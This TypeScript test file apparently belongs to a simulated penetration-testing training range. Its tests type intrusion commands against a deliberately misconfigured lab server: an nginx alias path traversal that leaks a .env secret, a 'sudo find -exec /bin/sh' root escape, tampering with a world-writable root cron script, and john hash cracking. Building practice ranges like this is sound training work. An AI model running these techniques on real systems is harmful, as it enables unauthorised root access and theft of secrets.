import { beforeEach, describe, expect, it } from 'vitest';
import { createHost, md5, parseSudoers, ROOT, sudoEscape, type Host, type HostSpec, type InputEvent, type Session, type World } from '@techverse/practice-room';
import { openRange } from './commands';
import { startServices } from './services';

const NOW = Date.UTC(2026, 11, 24, 20, 30, 0);
const KEY = 'AAAAC3NzaC1lZDI1NTE5AAAAIrangetestkeyrangetestkey';

const ATTACKER: HostSpec = {
  id: 'box',
  name: 'box',
  ip: '10.0.0.2',
  tools: ['nmap', 'gobuster', 'john', 'redis-cli'],
  accounts: [{ name: 'me', uid: 1000 }],
  files: { '/home/me/words.txt': { content: 'paper\nstapler\nstatic../\nstatic\n', owner: 'me' } },
};

const SERVER: HostSpec = {
  id: 'web',
  name: 'web',
  ip: '10.0.0.20',
  accounts: [
    { name: 'ops', uid: 1000 },
    { name: 'mia', uid: 1001, password: 'Stapler2026!' },
  ],
  services: [
    { id: 'ssh', unit: 'ssh', description: 'ssh', files: [] },
    { id: 'nginx', unit: 'nginx', description: 'web', files: [] },
    { id: 'redis', unit: 'redis-server', description: 'redis', files: [] },
  ],
  redis: { 'session:1': 'mia' },
  files: {
    '/etc/sudoers.d/ops': { content: 'ops ALL=(ALL) NOPASSWD: ALL\n', mode: 0o440 },
    '/etc/sudoers.d/mia': { content: 'mia ALL=(root) NOPASSWD: /usr/bin/find /srv/backups *\n', mode: 0o440 },
    '/home/ops/.ssh/authorized_keys': { content: `ssh-ed25519 ${KEY} ops\n`, owner: 'ops', mode: 0o600 },
    '/etc/nginx/sites-enabled/web': 'server {\n  listen 80;\n  location /static {\n    alias /srv/web/static/;\n  }\n}\n',
    '/etc/redis/redis.conf': 'bind 0.0.0.0\nprotected-mode no\n',
    '/etc/ssh/sshd_config': 'Include /etc/ssh/sshd_config.d/*.conf\nPasswordAuthentication no\n',
    '/etc/ssh/sshd_config.d/50-cloud.conf': 'PasswordAuthentication yes\n',
    '/srv/web/.env': 'SECRET=boat\n',
    '/srv/web/static/logo.svg': '<svg/>',
    '/srv/backups/old.tar': 'old',
    '/root/flag.txt': { content: 'flag', mode: 0o600 },
    '/opt/job.sh': { content: '#!/bin/bash\necho ran >> /var/log/job.log\n', mode: 0o777 },
    '/etc/cron.d/job': '* * * * * root /opt/job.sh\n',
  },
};

let session: Session;
let world: World;
let web: Host;

function build(): Session {
  const hosts = [createHost(ATTACKER, NOW), createHost(SERVER, NOW)];
  world = { hosts: new Map(hosts.map((host) => [host.id, host])), now: NOW, facts: new Set(), scope: '10.0.0.0/24' };
  for (const host of hosts) startServices(world, host);
  web = hosts[1];
  return openRange(world, hosts[0], 'me');
}

const textOf = (line: Session['lines'][number]): string => (typeof line.text === 'string' ? line.text : line.text.en);

/** Types lines and returns everything the last one printed. */
function type(...lines: string[]): string {
  let from = 0;
  for (const text of lines) {
    from = session.lines.at(-1)?.id ?? 0;
    session.send({ kind: 'line', text });
  }
  return session.lines
    .filter((line) => line.id > from && line.kind !== 'command')
    .map(textOf)
    .join('\n');
}

beforeEach(() => {
  session = build();
});

describe('the shell', () => {
  it('pipes, redirects, expands and joins commands', () => {
    expect(type("frobnicate x; echo 'b\nc' | cat")).toContain('command not found');
    expect(type('echo -e "b\\na\\nb" | sort | uniq -c | sort -nr | head -1')).toMatch(/^\s+2 b$/);
    expect(type('echo one > f; echo two >> f; wc -l f; cat < f')).toBe('2 f\none\ntwo');
    expect(type('ls *.txt')).toBe('words.txt');
    expect(type("echo '*.txt' $USER ~")).toBe('*.txt me /home/me');
    expect(type('false && echo no || echo yes')).toBe('yes');
    expect(type('cat nothing 2>/dev/null; echo $?')).toBe('1');
    expect(type('echo "$(whoami)@$(hostname)" $(echo a b | wc -w) \'$(whoami)\'')).toBe('me@box 2 $(whoami)');
    expect(type("echo 'one 11 two 22' | grep -o '[0-9]\\+'")).toBe('11\n22');
  });

  it('keeps variables, also in front of a command', () => {
    expect(type('IP=10.0.0.7; WORDS="two words"')).toBe('');
    expect(type('echo $IP "$WORDS" ${IP}')).toBe('10.0.0.7 two words 10.0.0.7');
    expect(type('OTHER=x echo still runs')).toBe('still runs');
  });

  it('says that it has no conditions, instead of looking for a program called while', () => {
    const answer = type('while true; do rm words.txt; done');
    expect(answer).toContain('no conditions');
    expect(answer).not.toContain('command not found');
    expect(type('ls words.txt; echo for example')).toBe('words.txt\nfor example');
  });

  it('completes commands and paths', () => {
    expect(session.complete('gobu').line).toBe('gobuster ');
    expect(session.complete('cat wo').line).toBe('cat words.txt ');
    expect(session.complete('ls /ho').line).toBe('ls /home/');
    expect(session.complete('n').options).toContain('nmap');
    expect(session.complete('zzz')).toEqual({ line: 'zzz', options: [] });
  });

  it('never writes a typed password on the screen', () => {
    type('ssh mia@10.0.0.20');
    expect(session.prompt).toMatchObject({ secret: true, asking: true });
    type('Stapler2026!');
    expect(session.prompt.text).toBe('mia@web:~$ ');
    expect(session.lines.map(textOf).join('\n')).not.toContain('Stapler2026!');
    expect(session.history).not.toContain('Stapler2026!');
  });

  it('cancels a question and an editor', () => {
    type('ssh mia@10.0.0.20');
    session.send({ kind: 'cancel' });
    expect(session.prompt.asking).toBe(false);
    type('nano note.txt');
    expect(session.editor).toMatchObject({ path: '/home/me/note.txt', isNew: true, readOnly: false });
    session.send({ kind: 'cancel' });
    expect(session.editor).toBeNull();
    type('nano note.txt');
    session.send({ kind: 'save', text: 'hello\n' });
    expect(type('cat note.txt')).toBe('hello');
  });

  it('reaches the same state again when the same input is replayed', () => {
    const events: InputEvent[] = ['nmap -sV -p- 10.0.0.20', 'ssh mia@10.0.0.20', 'Stapler2026!', 'sudo find /srv/backups -name old.tar -exec /bin/sh \\;', 'cat /root/flag.txt'].map((text) => ({ kind: 'line', text }));
    for (const event of events) session.send(event);
    const first = { lines: session.lines, facts: [...world.facts], now: world.now };
    session = build();
    for (const event of events) session.send(event);
    expect({ lines: session.lines, facts: [...world.facts], now: world.now }).toEqual(first);
    expect(first.lines.at(-1)?.text).toBe('flag');
  });
});

describe('the network', () => {
  it('refuses everything outside the scope', () => {
    for (const command of ['nmap 8.8.8.8', 'curl http://example.com/', 'ssh root@192.168.1.1', 'redis-cli -h 1.1.1.1', 'ping 10.0.1.1', 'gobuster dir -u http://example.com -w words.txt']) {
      expect(type(command), command).toContain('outside the agreed scope');
    }
    expect(world.facts).toContain('out-of-scope');
  });

  it('shows the uncommon port only to a full scan', () => {
    expect(type('nmap 10.0.0.20')).not.toContain('6379');
    expect(type('nmap -p- 10.0.0.20')).toContain('6379/tcp open');
    expect(world.facts).toContain('scan:web:6379');
  });

  it('serves files outside an alias that misses its slash, until the slash is there', () => {
    expect(type('curl http://10.0.0.20/static/logo.svg')).toBe('<svg/>');
    expect(type('curl http://10.0.0.20/static../.env')).toBe('SECRET=boat');
    // curl itself removes ordinary dot segments, so this never reaches the server as typed.
    expect(type('curl http://10.0.0.20/static/../.env')).toContain('404');
    web.fs.seed({ '/etc/nginx/sites-enabled/web': 'server {\n  listen 80;\n  location /static/ {\n    alias /srv/web/static/;\n  }\n}\n' });
    expect(type('curl http://10.0.0.20/static../.env')).toBe('SECRET=boat');
    session.runAs(web, 'root', 'systemctl reload nginx');
    expect(type('curl http://10.0.0.20/static../.env')).toContain('404');
    expect(type('curl http://10.0.0.20/static/logo.svg')).toBe('<svg/>');
  });

  it('keeps a broken configuration from being loaded', () => {
    web.fs.seed({ '/etc/nginx/sites-enabled/web': 'server {\n  listen 80\n}\n' });
    expect(session.runAs(web, 'root', 'nginx -t').code).not.toBe(0);
    expect(session.runAs(web, 'root', 'systemctl reload nginx').code).not.toBe(0);
    expect(type('curl http://10.0.0.20/static/logo.svg')).toBe('<svg/>');
  });

  it('drops traffic at the firewall and notices a service that listens locally', () => {
    session.runAs(web, 'root', 'ufw allow 22/tcp\nufw allow 80/tcp\nufw --force enable');
    expect(type('nmap -p 6379 10.0.0.20')).toMatch(/6379\/tcp filtered/);
    session.runAs(web, 'root', 'ufw disable');
    session.runAs(web, 'root', "sed -i 's/0.0.0.0/127.0.0.1/' /etc/redis/redis.conf\nsystemctl restart redis-server");
    expect(type('redis-cli -h 10.0.0.20 PING')).toContain('Connection refused');
  });
});

describe('accounts', () => {
  it('takes the first value sshd reads, so a drop-in file wins', () => {
    expect(session.runAs(web, 'root', 'sshd -T').out).toMatch(/passwordauthentication yes/i);
    type('ssh mia@10.0.0.20', 'Stapler2026!');
    expect(session.frame.host.id).toBe('web');
    type('exit');
    session.runAs(web, 'root', 'rm /etc/ssh/sshd_config.d/50-cloud.conf\nsystemctl reload ssh');
    expect(type('ssh mia@10.0.0.20')).toContain('Permission denied (publickey)');
  });

  it('logs in with a key only when the server knows it', () => {
    session.runAs(web, 'root', 'rm /etc/ssh/sshd_config.d/50-cloud.conf; systemctl reload ssh');
    expect(type('ssh ops@10.0.0.20')).toContain('Permission denied (publickey)');
    session.world.hosts.get('box')?.fs.seed({ '/home/me/.ssh/id_ed25519': { content: `lab-key ${KEY} me\n`, owner: 'me', mode: 0o600 } });
    type('ssh ops@10.0.0.20');
    expect(session.prompt.text).toBe('ops@web:~$ ');
  });

  it('turns a wildcard in sudoers into a root shell', () => {
    type('ssh mia@10.0.0.20', 'Stapler2026!');
    expect(type('cat /root/flag.txt')).toContain('Permission denied');
    expect(type('sudo cat /root/flag.txt')).not.toContain('flag\n');
    session.send({ kind: 'cancel' });
    type('sudo find /srv/backups -name old.tar -exec /bin/sh \\;');
    expect(session.prompt.text).toContain('root@web');
    expect(type('cat /root/flag.txt')).toBe('flag');
    expect(world.facts).toContain('root:web:mia');
    expect(sudoEscape(web, 'mia')).toContain('find');
    web.fs.remove('/etc/sudoers.d/mia', ROOT, false);
    expect(sudoEscape(web, 'mia')).toBeNull();
  });

  it('runs a script anyone can change as root, once a minute', () => {
    type('ssh mia@10.0.0.20', 'Stapler2026!');
    type("echo 'cp /root/flag.txt /tmp/flag; chmod 644 /tmp/flag' >> /opt/job.sh");
    expect(type('cat /tmp/flag')).toContain('No such file');
    type('sleep 60');
    expect(type('cat /tmp/flag')).toBe('flag');
    expect(world.facts).toContain('cron:web');
  });

  it('reports a sudoers line that sudo cannot read', () => {
    expect(parseSudoers('x', 'mia ALL=(root) NOPASSWD: find\n').errors).toHaveLength(1);
    expect(parseSudoers('x', '%ops ALL=(ALL:ALL) ALL\n').rules).toMatchObject([{ who: '%ops', command: 'ALL', nopasswd: false }]);
  });

  it('cracks a hash only when the word, or a common change to it, is in the list', () => {
    world.hosts.get('box')?.fs.seed({ '/home/me/h': { content: `ann:${md5('paper')}\nmia:${md5('Stapler2026!')}\nlin:${md5('v7#Kq-tuba')}\n`, owner: 'me' } });
    expect(type('john --format=raw-md5 --wordlist=words.txt h')).toContain('(ann)');
    expect(world.facts).not.toContain('cracked:mia');
    type('john --format=raw-md5 --wordlist=words.txt --rules h');
    expect(world.facts).toContain('cracked:mia');
    expect(type('john --show --format=raw-md5 h')).toContain('2 password hashes cracked, 1 left');
  });
});
